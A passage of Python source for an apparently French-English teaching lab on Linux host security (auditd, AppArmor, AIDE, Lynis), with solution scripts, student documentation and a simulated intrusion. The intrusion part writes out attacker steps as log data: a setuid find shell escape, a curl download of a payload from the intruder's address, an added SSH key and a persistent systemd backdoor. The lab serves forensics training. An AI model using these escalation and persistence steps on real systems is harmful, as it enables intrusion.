    return _write({AIDE_CONF: aide_conf(d)}) + repair + SEND_REFERENCE + week_script(d) + repair + SEND_REFERENCE


def nightly_script(d) -> str:
    return (f"#!/bin/sh\n# the check of the night, against the reference of vault\nt=$(mktemp -d)\ntrap 'rm -rf $t' EXIT\n"
            + _ssh("scp") + f" admin@vault:{VAULT_REFERENCE} $t/aide.db || exit 1\n"
            f"sed \"s,^database_in=.*,database_in=file:$t/aide.db,\" {AIDE_CONF} > $t/aide.conf\n"
            f"aide --config $t/aide.conf --check > {NIGHTLY_LOG}\n")


def nightly_units(d) -> Dict[str, str]:
    return {f"/etc/systemd/system/{NIGHTLY}.service": f"[Unit]\nDescription=Integrity check\n\n[Service]\nType=oneshot\nExecStart={NIGHTLY_SCRIPT}\n",
            f"/etc/systemd/system/{NIGHTLY}.timer": f"[Unit]\nDescription=Integrity check every night\n\n[Timer]\nOnCalendar=*-*-* {d.nightly}:00\n"
                                                    "Persistent=true\n\n[Install]\nWantedBy=timers.target\n"}


def solve_nightly(d) -> str:
    return (_write({NIGHTLY_SCRIPT: nightly_script(d)}, 0o755) + _write(nightly_units(d))
            + f"systemctl daemon-reload\nsystemctl enable -q --now {NIGHTLY}.timer\n")


# ---------------------------------------------------------------------------
# part 4
# ---------------------------------------------------------------------------


def solve_finding(d, test: str) -> str:
    if test == PASSWORD_AGE:
        return (f"sed -i -e 's/^PASS_MAX_DAYS.*/PASS_MAX_DAYS {d.max_days}/' -e 's/^PASS_MIN_DAYS.*/PASS_MIN_DAYS {d.min_days}/' /etc/login.defs\n")
    if test == UMASK:
        return "echo 'UMASK 027' >> /etc/login.defs\necho 'umask 027' > /etc/profile.d/umask.sh\n"
    if test == KERNEL:
        return (_write({"/etc/sysctl.d/60-policy.conf": "".join(f"{name} = {KERNEL_SETTINGS[name]}\n" for name in d.kernel)})
                + "sysctl -q -p /etc/sysctl.d/60-policy.conf\n")
    if test == BANNER:
        return f"echo '{BANNER_TEXT}' | tee /etc/issue > /etc/issue.net\n"
    if test == PROTOCOLS:
        return _write({"/etc/modprobe.d/protocols.conf": "".join(f"install {name} /bin/false\n" for name in PROTOCOL_NAMES)})
    if test == DRIVER:
        return "echo 'install usb-storage /bin/false' > /etc/modprobe.d/usb-storage.conf\n"
    if test == MODES:
        return f"chmod 700 {' '.join(CRON_DIRS)}\nchmod 600 /etc/ssh/sshd_config\n"
    return "systemctl enable -q --now auditd audit-rules 2> /dev/null || systemctl start auditd\n"


def solve_left_out(d) -> str:
    return _write({"/etc/lynis/custom.prf": "".join(f"skip-test={test}\n" for test in d.left_out)})


def solve_posture(d) -> str:
    return "".join(solve_finding(d, test) for test in d.findings) + solve_left_out(d)


# ---------------------------------------------------------------------------
# part 5
# ---------------------------------------------------------------------------


def stolen_hash_cmd(d) -> str:
    return f"openssl passwd -6 -salt {d.stolen_salt} {d.stolen_password}"


def keeper_conf_text(d, after: bool = True) -> str:
    return f"# {d.keeper_conf}: settings\nlisten = 127.0.0.1\nretention_days = {_rnd(d, 'keeper').randint(20, 90) if after else 7}\n"


def keeper_tool_text(d) -> str:
    return f"#!/bin/sh\n# {d.keeper_tool}: for the monitoring ({d.keeper})\ngrep -c . /etc/{d.keeper_conf}.conf\n"


def backdoor_text(d) -> str:
    return f"#!/bin/sh\n# {d.backdoor}\nwhile :; do\n    : > /dev/null      # calls {d.intruder_address}, in real life\n    sleep 60\ndone\n"


def unit_text(d) -> str:
    return (f"[Unit]\nDescription={d.unit.replace('-', ' ').capitalize()}\n\n[Service]\nExecStart={d.backdoor_path}\n\n"
            "[Install]\nWantedBy=multi-user.target\n")


def night_log(d) -> str:
    """The audit log of the night: the programs that people run (key ``programs``), and what they write in ``/etc``,
    ``/usr/local`` and the ``.ssh`` directories (key ``files``)."""
    rnd = _rnd(d, "night")
    log = audit_rules.AuditLog({"admin": 1000, **d.uids}, rnd, serial=rnd.randrange(2000, 9000), pid=rnd.randrange(900, 3000))
    office = [str(ip) for ip in rnd.sample(list(d.nets.lan.hosts())[20:], 5)]
    quiet = (("/usr/bin/ls", ("ls", "-l")), ("/usr/bin/cat", ("cat", "todo.txt")), ("/usr/bin/df", ("df", "-h")),
             ("/usr/bin/uptime", ("uptime",)), ("/usr/bin/less", ("less", "notes.txt")), ("/usr/bin/grep", ("grep", "-r", "invoice", ".")),
             ("/usr/bin/tail", ("tail", "report.txt")))
    # the evening and the morning: ordinary sessions, the real owner of the stolen account among them
    start = d.night
    visits = [*rnd.sample(d.people, len(d.people)), *rnd.sample(d.people, 3)]
    for name, when in zip(visits, sorted(start + rnd.randrange(0, 9000) for _ in visits)):      # the sessions have their numbers in order
        when, session = log.login(when, name, rnd.choice(office))
        for exe, command in rnd.sample(quiet, rnd.randint(2, 5)):
            when = log.run(when + rnd.uniform(4, 60), session, exe, command)
        log.logout(when + rnd.uniform(10, 200), session)
    # somebody tries names all night, in vain
    when = start + rnd.randrange(3000, 6000)
    for _ in range(26):
        when = log.failed_login(when + rnd.uniform(2, 240), rnd.choice([*d.people, "admin", "oracle", "test", "guest"]), d.noise_address)
    # the administrator who works late: what they change is to be kept
    when, session = log.login(start + rnd.randrange(9500, 11000), d.keeper, office[0])
    when = log.sudo(when + 20, session, "/usr/bin/find", ["find", "/var/log", "-size", "+10M"])
    when = log.sudo(when + 45, session, "/usr/bin/tee", ["tee", f"/etc/{d.keeper_conf}.conf"], writes=[f"/etc/{d.keeper_conf}.conf"])
    when = log.sudo(when + 80, session, "/usr/bin/install", ["install", "-m", "755", d.keeper_tool, f"/usr/local/sbin/{d.keeper_tool}"],
                    writes=[f"/usr/local/sbin/{d.keeper_tool}"])
    log.logout(when + 30, session)
    # the intruder: two wrong passwords, then the right one
    when = start + rnd.randrange(14500, 19000)
    for _ in range(2):
        when = log.failed_login(when + rnd.uniform(3, 9), d.stolen, d.intruder_address)
    when, session = log.login(when + 5, d.stolen, d.intruder_address)
    for exe, command in (("/usr/bin/id", ("id",)), ("/usr/bin/cat", ("cat", "/etc/passwd")), ("/usr/bin/uname", ("uname", "-a"))):
        when = log.run(when + rnd.uniform(3, 12), session, exe, command)
    if d.way == SUDO_RULE:
        when = log.run(when + 9, session, "/usr/bin/sudo", ["sudo", "-l"], setuid=True)
        when = log.sudo(when + 14, session, d.way_tool, SUDO_TOOLS[d.way_tool])
        root = dict(root=True)
    else:
        when = log.run(when + 9, session, "/usr/bin/find", ["find", "/", "-perm", "-4000"])
        when = log.run(when + 14, session, d.way_tool, [d.way_tool, ".", "-maxdepth", "0", "-exec", "/bin/sh", "-p", ";"], setuid=True)
        root = dict(setuid=True)
    when = log.run(when, session, "/usr/bin/dash", ["/bin/sh"] + ([] if d.way == SUDO_RULE else ["-p"]), **root)
    when = log.run(when + 6, session, "/usr/bin/id", ["id"], **root)
    when = log.run(when + 11, session, "/usr/bin/curl", ["curl", "-s", "-o", "/tmp/.x", f"http://{d.intruder_address}/x"], **root)
    for kind in d.order:
        if kind == KEY_FILE:
            when = log.run(when + rnd.uniform(5, 25), session, "/usr/bin/tee", ["tee", "-a", d.key_file], writes=[d.key_file], **root)
        elif kind == BACKDOOR:
            when = log.run(when + rnd.uniform(5, 25), session, "/usr/bin/install", ["install", "-m", "755", "/tmp/.x", d.backdoor_path],
                           writes=[d.backdoor_path], **root)
        else:
            when = log.run(when + rnd.uniform(5, 25), session, "/usr/bin/tee", ["tee", d.unit_path], writes=[d.unit_path], **root)
    when = log.run(when + 8, session, "/usr/bin/systemctl", ["systemctl", "enable", "--now", d.unit], **root)
    when = log.run(when + 5, session, "/usr/bin/rm", ["rm", "/tmp/.x"], **root)
    log.logout(when + 7, session)
    return log.text()


def night_report(d) -> str:
    """The AIDE report of that morning: what the intruder and the administrator did, side by side."""
    conf = f"/etc/{d.keeper_conf}.conf"
    own = d.keeper_public + "\n"
    return hs.render_aide_report(
        utc(d.night + 8 * 3600), _rnd(d, "report").randrange(900, 1500),
        added=[d.backdoor_path, d.unit_path, f"/usr/local/sbin/{d.keeper_tool}"],
        changed=[(d.key_file, str(len(own)), str(len(own + d.intruder_public) + 1)),
                 (conf, str(len(keeper_conf_text(d, after=False))), str(len(keeper_conf_text(d))))])


def given_breach(d) -> str:
    log = base64.b64encode(gzip.compress(night_log(d).encode(), 9, mtime=0)).decode()
    script = (_people(d, d.people) + f"usermod -aG sudo {d.keeper}\nusermod -p \"$({stolen_hash_cmd(d)})\" {d.stolen}\n"
              + f"install -d -m 700 -o {d.keeper} -g {d.keeper} /home/{d.keeper}/.ssh\n"
              + _write({d.key_file: f"{d.keeper_public}\n{d.intruder_public}\n"}, 0o600, f"{d.keeper}:{d.keeper}")
              + _write({f"/etc/{d.keeper_conf}.conf": keeper_conf_text(d), d.unit_path: unit_text(d)})
              + _write({f"/usr/local/sbin/{d.keeper_tool}": keeper_tool_text(d), d.backdoor_path: backdoor_text(d)}, 0o755))
    if d.way == SUDO_RULE:
        script += _write({"/etc/sudoers.d/maintenance": f"{d.stolen} ALL=(root) NOPASSWD: {d.way_tool}\n"}, 0o440)
    else:
        script += f"install -m 4755 /usr/bin/find {d.way_tool}\n"
    return (script + f"install -d -m 750 -g admin {EVIDENCE}\necho {log} | base64 -d | gzip -d > {EVIDENCE}/audit.log\n"
            + _write({f"{EVIDENCE}/aide-report.txt": night_report(d)}) + f"chmod 644 {EVIDENCE}/audit.log\n"
            + f"systemctl daemon-reload\nsystemctl enable -q --now {d.unit}\n")


def solve_breach(d) -> str:
    hole = "rm -f /etc/sudoers.d/maintenance\n" if d.way == SUDO_RULE else f"rm -f {d.way_tool}\n"
    return (f"systemctl disable -q --now {d.unit} 2> /dev/null || true\nrm -f {d.unit_path} {d.backdoor_path}\nsystemctl daemon-reload\n"
            f"sed -i '\\|{public_key_blob(d.intruder_public)}|d' {d.key_file}\n{hole}usermod -L {d.stolen}\n")


GIVEN = {"vault": given_vault, "audit": given_audit, "confine": given_confine, "integrity": given_integrity, "breach": given_breach,
         "refused": given_refused}


# ---------------------------------------------------------------------------
# NetScheme
# ---------------------------------------------------------------------------


class NetScheme(NetScheme0):
    _machine_specs = {
        "audit": {**uml.GUEST_MACHINE, "image": IMAGE, "color": "lightyellow"},
        "confine": {**uml.GUEST_MACHINE, "image": IMAGE, "color": "lightyellow"},
        "integrity": {**uml.GUEST_MACHINE, "image": IMAGE, "color": "lightyellow"},
        "posture": {**uml.GUEST_MACHINE, "image": IMAGE, "color": "lightblue"},
        "breach": {**uml.GUEST_MACHINE, "image": IMAGE, "color": "lightblue"},
        "refused": {**uml.GUEST_MACHINE, "image": IMAGE, "color": "lightblue"},
        "vault": {**uml.GUEST_MACHINE, "image": IMAGE, "color": "lightgreen"},
    }
    _network_specs = {"lan": {"mode": "switch"}}
    _topology = TOPOLOGY

    def __init__(self, data, running_lab_name):
        super().__init__(data=data, running_lab_name=running_lab_name)
        self.informations = (
            no_tr("## ") + title + no_tr("\n")
            + tr("**Contents**\n") + info_toc()
            + info_subtitle(tr("What a host can say about itself"), tag="why")
            + tr("""

A firewall and good passwords keep people out. This lab is about what comes next: a program has a flaw, or an account was
stolen, and somebody **is** on the machine. Four tools of any Linux system answer four questions:

| question | tool | what it does |
|----------|------|--------------|
| who did what, and when? | **auditd** | the kernel records the system calls that rules describe |
| what may this program touch? | **AppArmor** | the kernel refuses what the profile of the program does not allow |
| which files changed? | **AIDE** | compares the files with a reference made when all was well |
| what is badly set? | **Lynis** | reads the settings and suggests repairs |

None of them stops everything, and root can switch each of them off. Two habits make them useful all the same: keep what
they produce **somewhere else** (a log or a reference that stays on the machine belongs to whoever becomes root there), and
**look at it**.
""")
            + info_subtitle(tr("The audit: who is who"), tag="auid")
            + tr("""

The kernel writes an event when a system call matches a rule; the daemon `auditd` stores it in `/var/log/audit/audit.log`.
Each event tells who made the call, with several identities:

| field | meaning |
|-------|---------|
| `auid` | the account that **logged in** (*audit uid*, or *login uid*). It never changes afterwards, not even through `sudo` or `su` |
| `uid` | the account that the process runs as |
| `euid` | the one whose rights it has (*effective*): 0 in a program that is setuid root, whoever started it |
| `ses` | the number of the session, the same from the login to the logout |

If `carol` logs in and types `sudo cat /etc/shadow`, the program `cat` has `uid=0`, `euid=0` and still `auid=` the number of
`carol`. That is what makes the audit worth more than a list of commands.

A service was started by no login: its `auid` is **unset**, which is written `unset`, `-1` or `4294967295` (the largest
number of 32 bits, hence *greater* than any other). Accounts of people have numbers from 1000 on (`UID_MIN` of
`/etc/login.defs`), so "a person" is written with two conditions:

```
-F auid>=1000 -F auid!=unset
```
""")
            + info_subtitle(tr("Writing audit rules"), tag="rules")
            + tr("""

A rule of system calls has a list and an action (`-a always,exit`), conditions that must **all** hold (`-F`), system calls
(`-S`) and a key (`-k`), a word of your choice that finds the events again:

```
-a always,exit -F arch=b64 -S execve,execveat -F euid=33 -k web-programs
-a always,exit -F arch=b64 -F dir=/srv/www -F perm=wa -F auid>=1000 -F auid!=unset -k web-by-hand
-a always,exit -F arch=b64 -F path=/etc/fstab -F perm=wa -k mounts
```

- `execve` and `execveat` are the calls that **start a program**;
- `path=` is one file, `dir=` a directory with all that is below it;
- `perm=` chooses the accesses: `r` read, `w` write (creating, renaming and deleting too), `x` execute, `a` attributes (owner,
  rights);
- `arch=b64`: the numbers of the calls depend on the architecture. Put it first.

A **watch** is a short form for a path, without other conditions: `-w /etc/fstab -p wa -k mounts` is the third rule above. It
works for a directory as well.

The kernel reads the rules in order and stops at the **first one that matches**. A `-a never,exit` rule placed before another
one makes an exception.

**Trying**: type `auditctl` followed by the rule (quotes around `>`: `-F 'auid>=1000'`). `auditctl -l` lists the rules
in the kernel, in its own spelling (`-1` for `unset`, the calls that `perm=` stands for); `auditctl -D` removes them all.
These rules are gone at the next boot.

**Keeping**: write the rules, without the word `auditctl` and without quotes, in a file of `/etc/audit/rules.d` whose name
ends with `.rules`. `augenrules --load` puts all these files together, in the order of their names, in
`/etc/audit/audit.rules`, and loads the result; the boot does the same. Never write in `audit.rules` itself.

**The log** is ruled by `/etc/audit/auditd.conf`: `max_log_file` is the size of a file in MiB, `num_logs` how many files are
kept, `max_log_file_action = ROTATE` what happens when one is full. `systemctl restart auditd` applies the change.
""")
            + info_subtitle(tr("Reading the audit log"), tag="ausearch")
            + tr("""

An event has several lines (*records*) with the same number: `SYSCALL` (who, which program, which key), `EXECVE` (the words of
the command), `CWD`, `PATH` (the files), `PROCTITLE`. `ausearch` puts them together:

```
ausearch -i -k mounts                       # by key; -i turns numbers into names
ausearch -i -k mounts -ts today             # since midnight; or: -ts recent (10 minutes), -ts 02/14/2027 08:30:00
ausearch -i -ua carol                       # an account, in any of its identities
ausearch -i -m USER_LOGIN -sv yes           # logins that succeeded; -sv no: those that failed
ausearch -i --session 12                    # all that a session did
ausearch -i -if /tmp/other.log -k mounts    # another file than the log of the machine
```

In a `SYSCALL` record, `exe=` is the full path of the program that made the call, `comm=` its short name. A file that is
changed may appear under its name with `nametype=CREATE`: many programs write a new file and rename it.

`aureport` makes tables: `aureport -l -i` (logins), `aureport -x --summary` (programs), `aureport -f -i` (files), `aureport -k
--summary` (keys). It takes `-if FILE` too. Add `--failed` or `--success`.

The times are those of the machine. Here every machine is in UTC.
""")
            + info_subtitle(tr("AppArmor: what a program may touch"), tag="apparmor")
            + tr("""

The rights of files depend on the **account**: a web service may read all that its account may read, `/etc/passwd` and the
badly protected files of others included. A **profile** of AppArmor depends on the **program**: it lists what this program may
do, and the kernel refuses the rest, root included. Both checks apply: a profile never gives a right that the account does not
have.

A profile is a text file of `/etc/apparmor.d`, named by habit after the path of the program, with dots:

```
abi <abi/4.0>,
include <tunables/global>

/usr/local/bin/thermo {
  include <abstractions/base>            # what nearly every program needs: the C library...
  include <abstractions/python>          # a program in Python

  network inet stream,                   # TCP over IPv4
  capability net_bind_service,           # a port below 1024

  /usr/local/bin/thermo r,               # a script is read by its interpreter
  /etc/thermo.conf r,
  /srv/thermo/pages/** r,
  owner /var/lib/thermo/* rw,
  /usr/bin/dash ix,
  include if exists <local/usr.local.bin.thermo>
}
```

- `r` read, `w` write, `a` append only, `k` lock, `m` map a library; `owner`: only files that belong to the account.
- `*` is any text **without** `/`, `**` any text **with** it: `/srv/thermo/pages/*` leaves out the files of the directories below.
- **Starting another program** needs a letter that says under which profile it runs: `ix` (*inherit*) under this same profile,
  `Px` under the profile of its own, `Cx` under a *child* profile written inside this one, `Ux` under none: `Ux` opens the cage.
  A shell script needs `rix`: its interpreter reads it. A profile must also be able to **read** the program it begins with; for a
  script with a profile of its own, this is the interpreter (`/usr/bin/dash rix`), else it dies with `Segmentation fault`.
- Rules end with a comma. `deny` refuses, and **wins** over every rule that allows. What it refuses is **not in the log**, unless one
  writes `audit deny`.
- The files of `/etc/apparmor.d/local` hold additions of the site; the profile includes them.

**The modes**: in *enforce*, what is not allowed is refused; in *complain*, all is allowed and what is missing is written in the
log. `aa-status` shows the profiles, and the processes of each.

| | |
|---|---|
| load a profile, or load it again after a change | `apparmor_parser -r /etc/apparmor.d/usr.local.bin.thermo` |
| change the mode | `aa-complain FILE`, `aa-enforce FILE` |
| remove from the kernel | `apparmor_parser -R FILE` |
| load every profile at each boot | `systemctl enable apparmor` |
| the profile of a process | `cat /proc/PID/attr/current`, `ps -eZ` |

A profile applies to the programs **started after it was loaded**: start the service again.
""")
            + info_subtitle(tr("Writing a profile, step by step"), tag="profile")
            + tr("""

1. `aa-autodep /usr/local/bin/thermo` writes a first, nearly empty profile in *complain* mode (or write the file yourself, with
   `flags=(complain)` before the brace).
2. Start the service again and make it do **everything** it does in a normal day: each page, each program it starts.
3. Read what was missing. With auditd at work, the messages of AppArmor are in its log:

```
grep 'apparmor="ALLOWED"' /var/log/audit/audit.log      # complain: allowed, would be refused
grep 'apparmor="DENIED"' /var/log/audit/audit.log       # enforce: refused
```

4. Add the rules: by hand, or with `aa-logprof`, which reads the log and asks about each message. The letter between parentheses is the
   key to press (`h` = `ix`, `a` = allow the proposal in brackets, `d` = deny, `s` = save), a number chooses another proposal.
   **Read before you press**: the first proposal is often an *abstraction* made for another kind of program, much wider than what you need;
   take the line with the path, and replace a file by its directory in the profile afterwards. For the network it proposes the
   ports of one connection: write `network inet stream,` yourself.
5. `aa-enforce`, start the service again, test everything again, **and** test what must be refused.

In a message, `profile=` is the profile, `name=` the file, `requested_mask=` the access that was asked (`c` = create: the rule
wants `w`), `denied_mask=` the one refused. A capability has `capname=` instead.
`ausearch -m AVC` does not find these messages: use `grep`.
""")
            + info_subtitle(tr("AIDE: which files changed"), tag="aide")
            + tr("""

AIDE goes through the files that its configuration names, and writes what it sees of them (owner, rights, size, hash of the
content) in a **reference**. Later, it does so again and shows the differences.

```
# /etc/aide/aide.conf
database_in=file:/var/lib/aide/aide.db              # the reference that a check reads
database_out=file:/var/lib/aide/aide.db.new         # where --init writes

Strict = p+u+g+s+m+sha256                           # a group of attributes, with a name of your choice
/etc Strict                                         # a path (a regular expression) and what is watched of it
/opt/thermo Strict
!/opt/thermo/tmp                                    # left out
```

`p` rights, `u` owner, `g` group, `s` size, `m` date of the content, `sha256` hash. **The hash matters**: whoever replaces a
file can give it the same size and the same date.

```
aide --config /etc/aide/aide.conf --config-check
aide --config /etc/aide/aide.conf --init            # then: mv aide.db.new aide.db
aide --config /etc/aide/aide.conf --check
```

- `--init` writes to `database_out`: the new reference is used only once you have renamed it. A check never changes anything.
- Leave out what changes all the time (caches, sessions): a report of a hundred lines is not read.
- In a report, `f++++` is a new file, `f----` a file that is gone; `f = ... mc. H` a changed one, each letter an attribute that
  differs. The details are below, old value on the left, new value on the right.
- After changes that you made or accept, make a new reference; else each check shows them again.

**Whoever is root can make the reference again** after their changes: the check then finds nothing. The reference must be kept
where the machine cannot change it, and brought back for a check: `database_in` names the copy.
""")
            + info_subtitle(tr("Lynis: what is badly set"), tag="lynis")
            + tr("""

`lynis audit system --quick` runs some 250 tests on the settings of a machine and changes nothing. A whole audit takes two to
three minutes here; a few tests take one second:

```
lynis audit system --quick --tests "SSH-7408 TIME-3104"
lynis show details SSH-7408                         # what this test saw in the last audit
```

The screen shows the summary; `/var/log/lynis-report.dat` has one line per suggestion, `/var/log/lynis.log` each step
of each test.

**A suggestion is not an order.** Some do not apply to a machine, some are repaired another way, some would break it. The policy
of the organisation decides. What was decided not to apply is written in `/etc/lynis/custom.prf`, one line per test, and does not
come back in each report:

```
skip-test=TIME-3104
```

Three places where settings are easy to get wrong:

- **kernel settings** (`sysctl`): `sysctl -w name=value` changes the running kernel, a file of `/etc/sysctl.d` ending with
  `.conf` the next boots. Both are needed; `sysctl -p FILE` applies a file.
- **modules**: `install NAME /bin/false` in a file of `/etc/modprobe.d` ending with `.conf` makes the loading of a module fail.
- **umask**: `UMASK` of `/etc/login.defs` is applied at each login by `pam_umask`, which then gives the group the rights of the owner when
  this group has the name of the account, as is usual on Debian (its option `nousergroups`, in `/etc/pam.d/common-session`, prevents
  this). `/etc/profile` and the files of `/etc/profile.d` come later. The only proof is to log in: `su - carol -c umask`.
""")
            + info_subtitle(tr("Reading an intrusion"), tag="intrusion")
            + tr("""

Work on copies, never on the machine first: each command you type there changes it. Then go **from the end to the
beginning**: a file that should not be there leads to the session that wrote it, the session to its login, the login to an
address.

1. **The files**: a report of AIDE gives the list of what changed. Some of it may be the work of an administrator.
2. **The session**: `ausearch -if` with the file (`-f NAME`) gives the event, hence `auid` and `ses`.
3. **The login** of that session: the address (`addr=`). A session at an unusual hour, from an unusual address, after a few failures,
   is a stolen password; hundreds of failures from one address are noise that never ends on the Internet.
4. **The way to root**: in the same session, the first program with `euid=0` that is not `sudo` itself. Two classics:
    - a rule of `sudo` that allows a program able to start another one (an editor, `awk`, `tar`...): one line, and it is a shell of
      root;
    - a program with the **setuid** bit that belongs to root: it runs with `euid=0` whoever starts it, while `uid` stays the account.
      `find / -xdev -perm -4000` lists them.
5. **What was left** to come back: an account, a key in `authorized_keys`, a program, a service started at each boot.

To clean up, take away **everything** the intruder left, close the way in and the way to root, and keep the rest. One thing
forgotten is enough for them to come back. On a real server, one installs the machine again: root may have
changed the tools you look with.
""")
            + info_subtitle(tr("Quick reference"), tag="reference")
            + tr("""

| to do | command |
|-------|---------|
| become root | `sudo -i` |
| rules in the kernel; from the files | `auditctl -l`; `augenrules --load` |
| state of the audit (`enabled`, `lost`) | `auditctl -s` |
| write a line in the log | `auditctl -m 'some text'` |
| events of a key | `ausearch -i -k KEY` |
| what sudo allows an account | `sudo -l -U ACCOUNT` |
| state of AppArmor | `aa-status` |
| check a profile without loading it | `apparmor_parser -Q FILE` |
| ask a web service | `curl -i 'http://127.0.0.1:PORT/PAGE?name=VALUE'`; add `--data TEXT` for a POST |
| state, log of a service | `systemctl status NAME`, `journalctl -u NAME` |
| lock an account | `usermod -L ACCOUNT` |
| list the timers | `systemctl list-timers` |

Manual pages: `audit.rules(7)`, `auditctl(8)`, `ausearch(8)`, `auditd.conf(5)`, `apparmor.d(5)`, `aide.conf(5)`,
`lynis(8)`, `systemd.timer(5)`.
""")
        )

    # -- states --------------------------------------------------------------------

    def _start(self, machine: str, fresh: bool = False):
        """One machine as it is at the beginning; *fresh*: it was used, its system is thrown away."""
        d = self.data
        uml.start_guest(self, machine, disks={}, fresh=fresh, nets=["eth0"], user="admin", kernel=hs.APPARMOR)
        uml.guest_script(self, machine, base_script(d, machine))
        if machine in GIVEN:
            uml.guest_script(self, machine, GIVEN[machine](d))

    @sre_state(user_allowed=False)
    def initial(self):
        for machine in MACHINES:
            self._start(machine)

    def save(self):
        for machine in MACHINES:
            uml.save_guest(self, machine)

    def restore(self):
        for machine in MACHINES:
            uml.restore_guest(self, machine)

    # -- the scenarios, for the students

    @sre_state(user_allowed=True, description=tr("Part 1: play a day of work on audit (a few seconds).",
                                                 fr="Partie 1 : jouer une journée de travail sur audit (quelques secondes)."))
    def office_day(self):
        uml.guest_script(self, "audit", day_script(self.data))

    @sre_state(user_allowed=True, multi_pass=True,
               description=tr("Part 3: play a week on integrity, once its reference is on vault.",
                              fr="Partie 3 : jouer une semaine sur integrity, une fois sa référence sur vault."))
    def quiet_week(self):
        d = self.data
        reference = self.cmd("vault", uml.guest_cmd(hs.aide_db_cmd(VAULT_REFERENCE)), allow_error=True, timeout=uml.COMMAND_TIMEOUT)[0]
        ready = reference_is_sound(d, hs.parse_aide_db(reference))
        uml.guest_script(self, "integrity", week_script(d) if ready else
                         _write({NEWS: WEEK_NOT_PLAYED}, 0o644, "admin:admin"), step=2)

    @sre_state(user_allowed=True, description=tr("Start part 1 again: the machine audit as at the beginning.",
                                                 fr="Recommencer la partie 1 : la machine audit comme au début."))
    def restart_part1(self):
        self._start("audit", fresh=True)

    @sre_state(user_allowed=True, description=tr("Start part 2 again: the machine confine as at the beginning.",
                                                 fr="Recommencer la partie 2 : la machine confine comme au début."))
    def restart_part2(self):
        self._start("confine", fresh=True)

    @sre_state(user_allowed=True, description=tr("Start part 3 again: the machine integrity as at the beginning, its reference on vault removed.",
                                                 fr="Recommencer la partie 3 : la machine integrity comme au début, sa référence sur vault supprimée."))
    def restart_part3(self):
        uml.guest_script(self, "vault", "rm -f /srv/references/*\n")
        self._start("integrity", fresh=True)

    @sre_state(user_allowed=True, description=tr("Start part 4 again: the machine posture as at the beginning.",
                                                 fr="Recommencer la partie 4 : la machine posture comme au début."))
    def restart_part4(self):
        self._start("posture", fresh=True)

    @sre_state(user_allowed=True, description=tr("Start part 5 again: the machine breach as at the beginning.",
                                                 fr="Recommencer la partie 5 : la machine breach comme au début."))
    def restart_part5(self):
        self._start("breach", fresh=True)

    @sre_state(user_allowed=True, description=tr("Start part 6 again: the machine refused as at the beginning.",
                                                 fr="Recommencer la partie 6 : la machine refused comme au début."))
    def restart_part6(self):
        self._start("refused", fresh=True)

    # -- the solutions

    def _solve_audit(self, remote: bool = False, locked: bool = False, day: bool = False):
        d = self.data
        if remote:
            uml.guest_script(self, "vault", solve_remote_vault(d))
        script = solve_audit(d) + (solve_remote_audit(d) if remote else "") + (day_script(d) if day else "")
        uml.guest_script(self, "audit", script + (solve_locked(d) if locked else ""), step=2)
        self.cmd("audit", REBOOT_IF_LOCKED, step=2, timeout=uml.START_TIMEOUT)

    def _solve_integrity(self, nightly: bool = False):
        d = self.data
        uml.guest_script(self, "integrity", solve_integrity(d) + (solve_nightly(d) if nightly else ""))

    @sre_state(user_allowed=False, description=tr("Part 1: solution (the rules, the retention; answers typed).",
                                                  fr="Partie 1 : solution (les règles, la conservation du journal ; réponses saisies)."))
    def solve_part1(self):
        self._solve_audit(day=True)

    @sre_state(user_allowed=False, description=tr("Part 2: solution (the profile of the service).",
                                                  fr="Partie 2 : solution (le profil du service)."))
    def solve_part2(self):
        uml.guest_script(self, "confine", solve_confine(self.data))

    @sre_state(user_allowed=False, description=tr("Part 3: solution (the reference, the week, the repair; answers typed).",
                                                  fr="Partie 3 : solution (la référence, la semaine, la réparation ; réponses saisies)."))
    def solve_part3(self):
        self._solve_integrity()

    @sre_state(user_allowed=False, description=tr("Part 4: solution (four findings, two tests left out).",
                                                  fr="Partie 4 : solution (quatre constats, deux tests écartés)."))
    def solve_part4(self):
        uml.guest_script(self, "posture", solve_posture(self.data))

    @sre_state(user_allowed=False, description=tr("Part 5: solution (answers typed, the machine cleaned).",
                                                  fr="Partie 5 : solution (réponses saisies, la machine nettoyée)."))
    def solve_part5(self):
        uml.guest_script(self, "breach", solve_breach(self.data))

    @sre_state(user_allowed=False, description=tr("Part 6: solution (the profile repaired).",
                                                  fr="Partie 6 : solution (le profil réparé)."))
    def solve_part6(self):
        uml.guest_script(self, "refused", solve_refused(self.data))

    @sre_state(user_allowed=False, description=tr("Bonus: solution (the audit log sent to vault).",
                                                  fr="Bonus : solution (le journal d'audit envoyé à vault)."))
    def solve_bonus_remote(self):
        uml.guest_script(self, "vault", solve_remote_vault(self.data))
        uml.guest_script(self, "audit", solve_remote_audit(self.data), step=2)

    @sre_state(user_allowed=False, description=tr("Bonus: solution (the check of the night), with part 3.",
                                                  fr="Bonus : solution (la vérification de la nuit), avec la partie 3."))
    def solve_bonus_nightly(self):
        self._solve_integrity(nightly=True)

    @sre_state(user_allowed=False, description=tr("Bonus: solution (the profile of the helper), with part 2.",
                                                  fr="Bonus : solution (le profil du programme auxiliaire), avec la partie 2."))
    def solve_bonus_helper(self):
        uml.guest_script(self, "confine", solve_confine(self.data, helper_profile=True))

    @sre_state(user_allowed=False, description=tr("Bonus: solution (the rules locked), with part 1.",
                                                  fr="Bonus : solution (les règles verrouillées), avec la partie 1."))
    def solve_bonus_locked(self):
        self._solve_audit(locked=True)

    @sre_state(user_allowed=False, description=tr("Reference solution: every part and every bonus, answers typed.",
                                                  fr="Solution de référence : toutes les parties et tous les bonus, réponses saisies."))
    def final(self):
        d = self.data
        self._solve_audit(remote=True, locked=True, day=True)
        uml.guest_script(self, "confine", solve_confine(d, helper_profile=True))
        self._solve_integrity(nightly=True)
        uml.guest_script(self, "posture", solve_posture(d))
        uml.guest_script(self, "breach", solve_breach(d))
        uml.guest_script(self, "refused", solve_refused(d))


# ---------------------------------------------------------------------------
# Grade
# ---------------------------------------------------------------------------


def _program(typed, path: str) -> bool:
    """A program, by its full path (``/bin`` is ``/usr/bin`` here) or by its name."""
    return same(typed, path, path=True) or same(typed, path.rsplit("/", 1)[1]) or same(f"/usr{typed}", path, path=True)


def policy(d, test: str):
    """What the policy asks for a finding of Lynis."""
    if test == PASSWORD_AGE:
        return tr("a new password lasts **{max} days** at most and **{min}** at least (`/etc/login.defs`)").format(max=d.max_days, min=d.min_days)
    if test == UMASK:
        return tr("the umask is **027**: as `UMASK` in `/etc/login.defs`, and in fact when an account logs in")
    if test == KERNEL:
